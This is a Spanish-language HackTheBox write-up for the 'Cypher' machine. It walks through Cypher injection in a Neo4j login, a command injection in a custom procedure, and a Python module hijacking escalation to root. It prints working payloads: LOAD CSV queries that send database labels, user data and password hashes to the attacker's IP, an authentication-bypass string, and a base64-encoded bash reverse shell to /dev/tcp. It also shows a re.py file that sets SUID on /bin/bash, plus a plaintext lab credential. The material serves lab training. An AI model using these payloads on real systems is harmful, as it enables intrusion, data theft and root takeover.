---
title: Cypher
platform: HackTheBox
difficulty: Medium
os: Linux
releaseDate: 2025-03-01
date: 2026-05-09
publishedAt: 2026-12-07
tags: [Cypher-Injection, Neo4j, sudoers, PythonHijacking, Linux, Medium, HTB]
image: ./thumb.png
imageShape: round
userRank: 5505
rating: 4.4
---

---

# Descripcion

Cypher es una máquina de dificultad media de Hack The Box que destaca por la explotación de una inyección en **Neo4j (Cypher Injection)** para obtener información sensible de la base de datos y evadir el sistema de autenticación. A partir de ahí, tendremos que identificar una vulnerabilidad de **Command Injection** para conseguir ejecución remota de comandos y obtener acceso inicial al sistema. Finalmente, mediante la enumeración de archivos y credenciales, podremos realizar un movimiento lateral y explotar un **Python Module Hijacking** para escalar privilegios hasta conseguir acceso como `root`.

---

# Enumeración

## Nmap

Comenzamos realizando un escaneo de todos los puertos para identificar los servicios expuestos en la máquina.

```bash
nmap -p- --open --min-rate 5000 -Pn -n -sS -v 10.129.231.244
```

![Pasted-image-20261207030450.png](./Images/Pasted-image-20261207030450.png)



Una vez identificados los puertos abiertos, realizamos un segundo escaneo para obtener información más detallada sobre los servicios y sus versiones.

```bash
nmap -p22,80 -sC -sV 10.129.231.244
```

![Pasted-image-20261207030455.png](./Images/Pasted-image-20261207030455.png)

## Web

Utilizamos `whatweb` para identificar las tecnologías empleadas por la aplicación web.

```bash
whatweb http://cypher.htb
```

![Pasted-image-20261207030459.png](./Images/Pasted-image-20261207030459.png)

- Web

![Pasted-image-20261207030505.png](./Images/Pasted-image-20261207030505.png)

Nos encontramos ante una página web que únicamente muestra un sistema de autenticación. A simple vista no parece haber nada más interesante, por lo que vamos a utilizar `gobuster` para comprobar si existen directorios o archivos adicionales.

```bash
gobuster dir -u http://cypher.htb -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -t 100 -x php,txt,html,php.bak
```

![Pasted-image-20261207030509.png](./Images/Pasted-image-20261207030509.png)

# Shell como neo4j

## SQL Injection

Interceptamos mediante `Burp Suite` la petición de inicio de sesión e intentamos realizar una inyección SQL (`SQLi`).

![Pasted-image-20261207030514.png](./Images/Pasted-image-20261207030514.png)

La aplicación nos devuelve un error de `Python`, por lo que ya sabemos que el backend está desarrollado en este lenguaje. Si analizamos el código fuente de la página de login, encontramos lo siguiente:

![Pasted-image-20261207030519.png](./Images/Pasted-image-20261207030519.png)

Vamos a acceder a la ruta `testing`, donde encontramos un archivo `.jar`.

![Pasted-image-20261207030527.png](./Images/Pasted-image-20261207030527.png)

Si analizamos su contenido, encontramos dos detalles interesantes: la versión de `Neo4j` utilizada y una función denominada `custom` que ejecuta un comando. Sin embargo, todavía no sabemos dónde ni en qué contexto se está ejecutando dicha función.

![Pasted-image-20261207030532.png](./Images/Pasted-image-20261207030532.png)

![Pasted-image-20261207030537.png](./Images/Pasted-image-20261207030537.png)

> [!NOTE]
> **Neo4j** es una base de datos orientada a grafos (*Graph Database*) implementada en Java. A diferencia de las bases de datos relacionales, que almacenan la información en tablas, Neo4j organiza los datos mediante **nodos** (vértices que representan entidades) y **relaciones** (aristas que conectan los nodos).
>
> Esta estructura permite consultar las conexiones entre diferentes elementos de forma eficiente, sin necesidad de realizar las costosas operaciones de unión (*JOIN*) habituales en las bases de datos relacionales.
>
> Neo4j utiliza un lenguaje de consulta propio denominado **Cypher**.

## Cypher Injection

Vamos a probar a realizar una `Cypher Injection`. Después de investigar un poco por Internet, encuentro varias consultas que nos permiten extraer información de la base de datos.

Referencia utilizada:

https://gzzcoo.gitbook.io/pentest-notes/cypher-injection

Para poder extraer la información, utilizaremos la funcionalidad `LOAD CSV` de Cypher, que permite realizar peticiones HTTP a una dirección externa. De esta manera, podemos hacer que la máquina víctima envíe los resultados de nuestras consultas a nuestro equipo.

Primero, levantamos un servidor HTTP con Python para recibir las peticiones:

```bash
python3 -m http.server 80
```

A continuación, interceptamos la petición de Burp Suite y enviamos el siguiente payload en el campo del usuario:

```sql
' RETURN 0 as _0 UNION CALL db.labels() yield label LOAD CSV FROM 'http://10.10.14.154/?l='+label as l RETURN 0 as _0 //
```

![Pasted-image-20261207030543.png](./Images/Pasted-image-20261207030543.png)

![Pasted-image-20261207030548.png](./Images/Pasted-image-20261207030548.png)

Con esto conseguimos enumerar las etiquetas (`labels`) existentes en la base de datos. Ahora vamos a extraer la información de los usuarios.


Utilizamos la siguiente inyección para recorrer los nodos etiquetados como `USER`, obtener sus propiedades y enviarlas mediante peticiones HTTP a nuestro servidor.

```sql
' OR 1=1 WITH 1 as a MATCH (f:USER) UNWIND keys(f) as p LOAD CSV FROM 'http://10.10.14.154/?' + p +'='+toString(f[p]) as l RETURN 0 as _0 //"
```

![Pasted-image-20261207030552.png](./Images/Pasted-image-20261207030552.png)


Realizamos el mismo procedimiento, pero esta vez buscando los nodos etiquetados como `SHA1` para obtener los hashes almacenados en la base de datos.

```sql
' OR 1=1 WITH 1 as a MATCH (f:SHA1) UNWIND keys(f) as p LOAD CSV FROM 'http://10.10.14.154/?' + p +'='+toString(f[p]) as l RETURN 0 as _0 //"
```

![Pasted-image-20261207030557.png](./Images/Pasted-image-20261207030557.png)

Obtenemos el siguiente hash:

```text
9f54ca4c130be6d529a56dee59dc2b2090e43acf
```

Ya tenemos información sobre los usuarios y un hash almacenado en formato `SHA1`. En este punto me quedé algo atascado y no tenía muy claro cómo continuar, así que utilicé un pequeño *hint*.

La idea es realizar un bypass del sistema de autenticación mediante la propia inyección. Podemos modificar la consulta para que devuelva un hash SHA1 que controlemos nosotros y utilizar como contraseña la palabra original de dicho hash.

Primero, generamos el hash SHA1 de una palabra que conozcamos. En mi caso, voy a utilizar `skunk`:

```bash
echo -n skunk | sha1sum
```

![Pasted-image-20261207030602.png](./Images/Pasted-image-20261207030602.png)

Obtenemos el siguiente resultado:

```text
642c0df33b674b0269f8147d32cedc4c65962a64
```

## Bypass del login

Ahora creamos nuestra inyección para modificar el resultado de la consulta y devolver el hash que acabamos de generar.

```sql
' OR true return "642c0df33b674b0269f8147d32cedc4c65962a64" as hash //
```

Para entender mejor qué estamos haciendo, esta sería la consulta completa resultante:

```sql
MATCH (u:USER)-[:SECRET]->(h:SHA1)  
WHERE u.name = '' OR true  
RETURN "642c0df33b674b0269f8147d32cedc4c65962a64" as hash //
```

Lo que conseguimos es que la condición `OR true` haga que la consulta devuelva nuestro resultado, independientemente del nombre de usuario. A continuación, sustituimos el hash original por el SHA1 que hemos generado previamente.

De esta forma, cuando la aplicación compare el hash devuelto por la consulta con el hash de nuestra contraseña (`skunk`), la comparación será válida, ya que ambos valores corresponden a la misma palabra.

Por tanto, enviamos las siguientes credenciales:

```text
user: ' OR true return '642c0df33b674b0269f8147d32cedc4c65962a64' as hash //
pass: skunk
```

![Pasted-image-20261207030607.png](./Images/Pasted-image-20261207030607.png)

![Pasted-image-20261207030612.png](./Images/Pasted-image-20261207030612.png)

¡Estamos dentro! Ahora tenemos acceso a un panel de control desde el que podemos ejecutar consultas sobre Neo4j.

Si pulsamos en `Select Query`, aparecen varias consultas predefinidas. Una de ellas nos llama especialmente la atención:

![Pasted-image-20261207030616.png](./Images/Pasted-image-20261207030616.png)

Como podemos observar, está utilizando la función `custom` que habíamos encontrado anteriormente al analizar el archivo `.jar`.

## Command Injection

Vamos a probar a ejecutar directamente esa función. Para ello, levantamos nuevamente nuestro servidor HTTP con Python y utilizamos nuestra dirección como argumento de la consulta.

![Pasted-image-20261207030621.png](./Images/Pasted-image-20261207030621.png)

![Pasted-image-20261207030626.png](./Images/Pasted-image-20261207030626.png)

Ahora vamos a realizar algunas pruebas para comprobar si podemos inyectar comandos. Después de probar diferentes opciones, observamos que utilizando `;` conseguimos que se ejecute un comando adicional.

![Pasted-image-20261207030633.png](./Images/Pasted-image-20261207030633.png)

Intento enviarme directamente una reverse shell, pero no consigo que funcione. Para comprobar qué está ocurriendo, primero pruebo a ejecutar un `whoami` codificado en `Base64`. Esta vez sí funciona.

![Pasted-image-20261207030637.png](./Images/Pasted-image-20261207030637.png)

Una vez comprobado que podemos ejecutar comandos, vamos a codificar nuestra reverse shell en `Base64` para enviarla y ejecutarla en la máquina víctima.

Primero, ponemos nuestra máquina a la escucha:

```bash
nc -nvlp 7777
```

A continuación, generamos el comando codificado en `Base64`:

```bash
echo "bash -c  'bash -i >& /dev/tcp/10.10.14.154/7777 0>&1'" | base64
```

Por último, enviamos la siguiente consulta desde el panel:

```text
CALL custom.getUrlStatusCode('http://10.10.14.154 ; echo YmFzaCAtYyAgJ2Jhc2ggLWkgPiYgL2Rldi90Y3AvMTAuMTAuMTQuMTU0Lzc3NzcgMD4mMSc=|base64 -d|bash')
```

![Pasted-image-20261207030642.png](./Images/Pasted-image-20261207030642.png)

¡Conseguimos una shell como el usuario `neo4j`!

# Shell como graphasm

## Enumeracion

Una vez dentro del sistema, vamos a enumerar los usuarios existentes. Encontramos al usuario `graphasm`, así que vamos a buscar archivos que le pertenezcan y que puedan proporcionarnos información útil.

```bash
find / -user "graphasm" 2>/dev/null
```

![Pasted-image-20261207030647.png](./Images/Pasted-image-20261207030647.png)

Entre los archivos encontrados, nos llama la atención `bbot_preset.yml`. Vamos a leer su contenido:

```bash
cat /home/graphasm/bbot_preset.yml
```

![Pasted-image-20261207030651.png](./Images/Pasted-image-20261207030651.png)

## Credenciales expuestas

Encontramos unas credenciales que parecen corresponder a un usuario del sistema. Primero probamos a utilizarlas con `neo4j`, pero no funcionan. Después probamos con `graphasm` y conseguimos acceder correctamente.

```text
user: graphasm
pass: cU4btyib.20xtCMCXkBmerhK
```

![Pasted-image-20261207030655.png](./Images/Pasted-image-20261207030655.png)

# Shell como root

## Enumeracion

Una vez dentro como `graphasm`, vamos a comprobar qué comandos podemos ejecutar con privilegios elevados.

```bash
sudo -l
```

![Pasted-image-20261207030704.png](./Images/Pasted-image-20261207030704.png)

Revisamos el archivo indicado en la configuración de `sudoers` para entender qué está ejecutando y cómo podemos aprovecharlo.

![Pasted-image-20261207030709.png](./Images/Pasted-image-20261207030709.png)

Observamos que se trata de un script desarrollado en `Python`. Antes de continuar, vamos a comprobar las rutas que utiliza Python para localizar e importar sus librerías.

```bash
python3 -c 'import sys; print(sys.path)'
```

![Pasted-image-20261207030712.png](./Images/Pasted-image-20261207030712.png)

## Python Hijacking

Como podemos observar, la primera ruta de búsqueda corresponde al directorio actual desde el que ejecutamos Python (`''`).

Esto nos permite intentar un ataque de **Python Module Hijacking**. La idea consiste en crear un módulo malicioso con el mismo nombre que una librería importada por el script, aprovechando que Python buscará primero en el directorio de trabajo actual.

En este caso, vamos a aprovechar la librería `re`. Nos desplazamos a `/tmp` y creamos un archivo llamado `re.py` con el siguiente contenido:

```python
import os
os.system("chmod +s /bin/bash")
```

De esta forma, cuando el script importe `re`, se ejecutará nuestro código y se establecerá el bit `SUID` en `/bin/bash`.

Ahora ejecutamos el script mediante `sudo`:

```bash
sudo /usr/local/bin/bbot
```

Comprobamos que se han aplicado correctamente los permisos:

```bash
ls -la /bin/bash
```

![Pasted-image-20261207030717.png](./Images/Pasted-image-20261207030717.png)


Una vez establecido el bit `SUID`, podemos iniciar una shell privilegiada utilizando la opción `-p` de Bash, que permite conservar los privilegios efectivos del proceso.

```bash
bash -p
```

![Pasted-image-20261207030722.png](./Images/Pasted-image-20261207030722.png)

¡Ya somos `root`! Con esto damos por finalizada la máquina **Cypher** de Hack The Box.